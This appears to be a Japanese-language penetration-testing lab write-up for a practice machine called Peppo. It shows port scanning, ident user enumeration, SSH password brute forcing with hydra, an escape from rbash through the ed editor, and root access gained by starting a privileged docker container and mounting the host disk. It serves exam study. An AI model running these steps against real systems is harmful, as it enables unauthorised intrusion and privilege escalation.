# Peppo

## Recon

```bash
rustscan -a $R -- -sV       

22/tcp    open  ssh               syn-ack ttl 61 OpenSSH 7.4p1 Debian 10+deb9u7 (protocol 2.0)
113/tcp   open  ident             syn-ack ttl 61 FreeBSD identd
5432/tcp  open  postgresql        syn-ack ttl 60 PostgreSQL DB 9.6.0 or later
8080/tcp  open  http              syn-ack ttl 60 WEBrick httpd 1.4.2 (Ruby 2.6.6 (2020-03-31))
10000/tcp open  snet-sensor-mgmt? syn-ack ttl 61
```

`identd` が動いているので、 `ident-user-enum` で確認してみる。

```bash
└─$ ident-user-enum $R 22 113 5432 8080 10000
ident-user-enum v1.0 ( http://pentestmonkey.net/tools/ident-user-enum )

192.168.152.60:22       root
192.168.152.60:113      nobody
192.168.152.60:5432     <unknown>
192.168.152.60:8080     <unknown>
192.168.152.60:10000    eleanor
```

`eleanor` というユーザーがいることがわかる。

`8080` は、msfを使用したcveが利用できそうだけどパス。
`10000` は、特に何も見つからない。

## Initial Access

`ssh` に `hydra` してみる。

```bash
┌──(banister㉿Tinkpad)-[~/projects/oscp/pg-plactice/peppo]
└─$ hydra -l username -P /usr/share/wordlists/john.lst ssh://$R -s 22 -f 
1 of 1 target completed, 0 valid password found
```

```bash
└─$ hydra -l eleanor -P /usr/share/wordlists/rockyou.txt ssh://$R -s 22 -Fv -t4 
[22][ssh] host: 192.168.152.60   login: eleanor   password: eleanor
[STATUS] attack finished for 192.168.152.60 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
```

`rockyou` だとみつかった。

## PE

```bash
└─$ ssh eleanor@$R
```

```bash
eleanor@peppo:~$ echo $SHELL
/bin/rbash
```

なんかおかしいと思ったら、 `rbash`
ほとんどのコマンドが使用できない。

```rbash
eleanor@peppo:~$ ls -la
total 28
drwxr-xr-x 4 eleanor eleanor 4096 Jul  9  2020 .
drwxr-xr-x 3 root    root    4096 May 25  2020 ..
-rw-r--r-- 1 eleanor eleanor   30 Jun  1  2020 .bashrc
drwxr-xr-x 2 eleanor eleanor 4096 Jun  1  2020 bin
drwxr-xr-x 2 root    root    4096 Jun  1  2020 helloworld
-rw-r--r-- 1 eleanor eleanor   33 Jul 26 22:26 local.txt
-rw-r--r-- 1 eleanor eleanor   30 Jun  1  2020 .profile

eleanor@peppo:~$ ls -la bin
total 8
drwxr-xr-x 2 eleanor eleanor 4096 Jun  1  2020 .
drwxr-xr-x 4 eleanor eleanor 4096 Jul  9  2020 ..
lrwxrwxrwx 1 root    root      10 Jun  1  2020 chmod -> /bin/chmod
lrwxrwxrwx 1 root    root      10 Jun  1  2020 chown -> /bin/chown
lrwxrwxrwx 1 root    root       7 Jun  1  2020 ed -> /bin/ed
lrwxrwxrwx 1 root    root       7 Jun  1  2020 ls -> /bin/ls
lrwxrwxrwx 1 root    root       7 Jun  1  2020 mv -> /bin/mv
lrwxrwxrwx 1 root    root       9 Jun  1  2020 ping -> /bin/ping
lrwxrwxrwx 1 root    root      10 Jun  1  2020 sleep -> /bin/sleep
lrwxrwxrwx 1 root    root      14 Jun  1  2020 touch -> /usr/bin/touch

eleanor@peppo:~$ echo $PATH
/home/eleanor/bin
```

`ed` があるので、rbashを抜けられるか試す。
[Hacking Articles](https://www.hackingarticles.in/multiple-methods-to-bypass-restricted-shell/)

```ed内
ed
!/bin/sh
$ cd /etc
$ ls /etc
adduser.conf            debian_version          hdparm.conf      logcheck        opt         rc6.d                      sudoers
adjtime                 default                 host.conf        login.defs      os-release  rcS.d                      sudoers.d
aliases                 deluser.conf            hostname         logrotate.conf  PackageKit  reportbug.conf             sysctl.conf
alternatives            dhcp                    hosts            logrotate.d     pam.conf    resolv.conf                sysctl.d
apm                     dictionaries-common     hosts.allow      machine-id      pam.d       rmt                        systemd
apt                     discover.conf.d         hosts.deny       magic           passwd      rpc                        terminfo
bash.bashrc             discover-modprobe.conf  init             magic.mime      passwd-     rsyslog.conf               timezone
bash_completion         dkms                    init.d           mailcap         perl        rsyslog.d                  tmpfiles.d
bash_completion.d       docker                  initramfs-tools  mailcap.order   pm          securetty                  ucf.conf
bindresvport.blacklist  dpkg                    inputrc          mailname        polkit-1    security                   udev
binfmt.d                emacs                   iproute2         manpath.config  ppp         selinux                    ufw
ca-certificates         email-addresses         iptables         mime.types      profile     services                   update-motd.d
ca-certificates.conf    environment             issue            mke2fs.conf     profile.d   sgml                       vim
calendar                exim4                   issue.net        modprobe.d      protocols   shadow                     vmware-tools
console-setup           fstab                   kernel           modules         python      shadow-                    wgetrc
containerd              fuse.conf               kernel-img.conf  modules-load.d  python2.7   shells                     X11
cron.d                  gai.conf                ldap             motd            python3     skel                       xdg
cron.daily              groff                   ld.so.cache      mtab            python3.5   ssh                        xml
cron.hourly             group                   ld.so.conf       mysql           rc0.d       ssl
cron.monthly            group-                  ld.so.conf.d     nanorc          rc1.d       staff-group-for-usr-local
crontab                 grub.d                  libaudit.conf    network         rc2.d       subgid
cron.weekly             gshadow                 locale.alias     networks        rc3.d       subgid-
dbus-1                  gshadow-                locale.gen       newt            rc4.d       subuid
debconf.conf            gss                     localtime        nsswitch.conf   rc5.d       subuid-
$ 
```

`cd` や、 `/` も使えるようになる。
`/etc/passwd` を確認。

```ed内
$ /bin/cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-timesync:x:100:102:systemd Time Synchronization,,,:/run/systemd:/bin/false
systemd-network:x:101:103:systemd Network Management,,,:/run/systemd/netif:/bin/false
systemd-resolve:x:102:104:systemd Resolver,,,:/run/systemd/resolve:/bin/false
systemd-bus-proxy:x:103:105:systemd Bus Proxy,,,:/run/systemd:/bin/false
_apt:x:104:65534::/nonexistent:/bin/false
Debian-exim:x:105:109::/var/spool/exim4:/bin/false
messagebus:x:106:110::/var/run/dbus:/bin/false
sshd:x:107:65534::/run/sshd:/usr/sbin/nologin
eleanor:x:1000:1000:eleanor,,,:/home/eleanor:/bin/rbash
identd:x:108:65534::/var/run/identd:/bin/false
```

`ed` 内で `rbash` から抜けることはできたが、オペレーションしずらいので、 `ed` ないで環境構築
これで、通常のbashオペレーションができる。

```bash
$ export PATH=/bin:/usr/bin:$PATH
$ echo $PATH
/bin:/usr/bin:/home/eleanor/bin
$ bash -i
```

特に新しい情報なし。同様に、 `/home` や `/root` などの特になし。

プロセスを確認する。

```bash
$ ps -ef
UID        PID  PPID  C STIME TTY          TIME CMD
root         1     0  0 Jul26 ?        00:00:00 /sbin/init
root         2     0  0 Jul26 ?        00:00:00 [kthreadd]
・・・(省略)・・・
root       505     1  0 Jul26 ?        00:00:00 /usr/sbin/rsyslogd -n
eleanor    507     1  0 Jul26 ?        00:00:00 /usr/bin/node /home/eleanor/helloworld/index.js
root       508     1  0 Jul26 ?        00:00:00 /usr/sbin/sshd -D
root       509     1  0 Jul26 tty1     00:00:00 /sbin/agetty --noclear tty1 linux
root       513     1  0 Jul26 ?        00:00:00 /usr/bin/containerd
root       514     1  0 Jul26 ?        00:00:01 /usr/bin/dockerd -H fd:// --containerd=/run/containerd/containerd.sock
root      1005   514  0 Jul26 ?        00:00:00 /usr/bin/docker-proxy -proto tcp -host-ip 0.0.0.0 -host-port 5432 -container-ip 172.17.0.3
root      1024   514  0 Jul26 ?        00:00:00 /usr/bin/docker-proxy -proto tcp -host-ip 0.0.0.0 -host-port 8080 -container-ip 172.17.0.2
root      1047   513  0 Jul26 ?        00:00:00 containerd-shim -namespace moby -workdir /var/lib/containerd/io.containerd.runtime.v1.linu
999       1065  1047  0 Jul26 ?        00:00:00 postgres
root      1073   513  0 Jul26 ?        00:00:00 containerd-shim -namespace moby -workdir /var/lib/containerd/io.containerd.runtime.v1.linu
999       1097  1073  0 Jul26 ?        00:00:01 /usr/local/bin/ruby bin/rails server -b 0.0.0.0
999       1192  1065  0 Jul26 ?        00:00:00 postgres: checkpointer  
999       1193  1065  0 Jul26 ?        00:00:00 postgres: background writer  
999       1194  1065  0 Jul26 ?        00:00:00 postgres: walwriter  
999       1195  1065  0 Jul26 ?        00:00:00 postgres: autovacuum launcher  
999       1196  1065  0 Jul26 ?        00:00:00 postgres: stats collector  
999       1197  1065  0 Jul26 ?        00:00:00 postgres: logical replication launcher  
root      1728     2  0 Jul26 ?        00:00:02 [kworker/0:6]
root      1729   508  0 Jul26 ?        00:00:00 sshd: eleanor [priv]
eleanor   1731     1  0 Jul26 ?        00:00:00 /lib/systemd/systemd --user
eleanor   1732  1731  0 Jul26 ?        00:00:00 (sd-pam)
eleanor   1738  1729  0 Jul26 ?        00:00:00 sshd: eleanor@pts/0
eleanor   1739  1738  0 Jul26 pts/0    00:00:00 -rbash
root      2865   513  0 01:31 ?        00:00:00 containerd-shim -namespace moby -workdir /var/lib/containerd/io.containerd.runtime.v1.linu
999       2881  2865  0 01:31 pts/0    00:00:01 /usr/local/bin/ruby bin/rails server -b 0.0.0.0
・・・(省略)・・・
```

`node`, `docker`, `rails` 何かが動いている。

`docker` の権限昇格を狙う。

[docker権限昇格PoC](https://github.com/yokohama/oreshic-record/wiki/docker%E6%A8%A9%E9%99%90%E6%98%87%E6%A0%BCPoC)

```bash
eleanor@peppo:~$ docker ps -a

CONTAINER ID        IMAGE               COMMAND                  CREATED             STATUS                     PORTS                    NAMES
326cfee15738        postgres            "docker-entrypoint.s…"   6 years ago         Up 24 months               0.0.0.0:5432->5432/tcp   postgres
71aa857fe988        redmine             "/docker-entrypoint.…"   6 years ago         Up 24 months               0.0.0.0:8080->3000/tcp   redmine
```

`--privileged` をつけてバックグラウンドで起動

```bash
eleanor@peppo:~$ docker run --privileged redmine &

eleanor@peppo:~$ docker ps -a
CONTAINER ID        IMAGE               COMMAND                  CREATED             STATUS                      PORTS                    NAMES
ef3210d21b72        redmine             "/docker-entrypoint.…"   17 seconds ago      Up 17 seconds               3000/tcp                 silly_satoshi
326cfee15738        postgres            "docker-entrypoint.s…"   6 years ago         Up 24 months                0.0.0.0:5432->5432/tcp   postgres
71aa857fe988        redmine             "/docker-entrypoint.…"   6 years ago         Up 24 months                0.0.0.0:8080->3000/tcp   redmine
```

権限昇格実行

```bash
eleanor@peppo:~$ docker exec -it ef3210d21b72 /bin/bash

root@ef3210d21b72:/usr/src/redmine# lsblk
NAME   MAJ:MIN RM  SIZE RO TYPE MOUNTPOINT
sda      8:0    0   10G  0 disk 
|-sda1   8:1    0    8G  0 part /usr/src/redmine/files
|-sda2   8:2    0    1K  0 part 
`-sda5   8:5    0    2G  0 part [SWAP]
sr0     11:0    1 1024M  0 rom  

root@ef3210d21b72:/usr/src/redmine# find / -name sda1 -print 2>/dev/null
/dev/sda1
/sys/devices/pci0000:00/0000:00:15.0/0000:03:00.0/host0/target0:0:0/0:0:0:0/block/sda/sda1
/sys/class/block/sda1
/sys/fs/ext4/sda1
/proc/fs/ext4/sda1

root@ef3210d21b72:/usr/src/redmine# ls /mnt

root@ef3210d21b72:/usr/src/redmine# mount /dev/sda1 /mnt
root@ef3210d21b72:/usr/src/redmine# ls /mnt
bin   dev  home        initrd.img.old  lib64       media  opt   root  sbin  sys  usr  vmlinuz
boot  etc  initrd.img  lib             lost+found  mnt    proc  run   srv   tmp  var  vmlinuz.old
root@ef3210d21b72:/usr/src/redmine# ls /mnt/root
proof.txt
root@ef3210d21b72:/usr/src/redmine# cat /mnt/root/proof.txt
227fd5ee9d19948ed29829021336563a
```

## Tag
identd,ident,peppo,docker,priv,ed
